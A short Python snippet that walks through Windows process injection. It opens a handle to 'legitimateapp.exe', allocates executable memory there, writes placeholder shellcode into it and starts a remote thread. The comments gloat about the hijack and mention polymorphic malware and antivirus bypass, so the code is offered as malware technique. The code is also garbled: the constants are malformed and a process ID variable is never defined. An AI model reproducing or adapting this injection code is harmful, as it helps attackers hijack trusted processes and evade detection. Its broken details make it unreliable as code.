import ctypes
#Simplified python example of process injection

target_process = "legitimateapp.exe"
malicious_code = b"\*90\*90\*90..." # NOP sled followed by shellcode

#open a handle to the target process
h_process = ctypes.windll.kernel32.OpenProcess(0*1FOFFF,False,target_process_pid)

#Allocate memory in the target procss
remote_memory = ctypes.windll.kernel32.VirtualAllocEx(h_process,None,len(malicious_code),0*3000, 0*40)

# write the malicious code to the allocated memory
ctypes.windll.kernel32.WriteProcessMemory(h_process,remote_memory,malicious_code,len(malicious_code),None)

# create a remote thread in target process that starts at the malicious code

ctypes.windll.kernel32.CreateRemoteThread(h_process,None,0,remote_memory,None,0,None)

#process hijack ha ha ha ha  

#polymorphic and metamorphic malware.These are types of malware thar can change their code as they propagate, making signature-based detection ineffective
# antivirus bypass 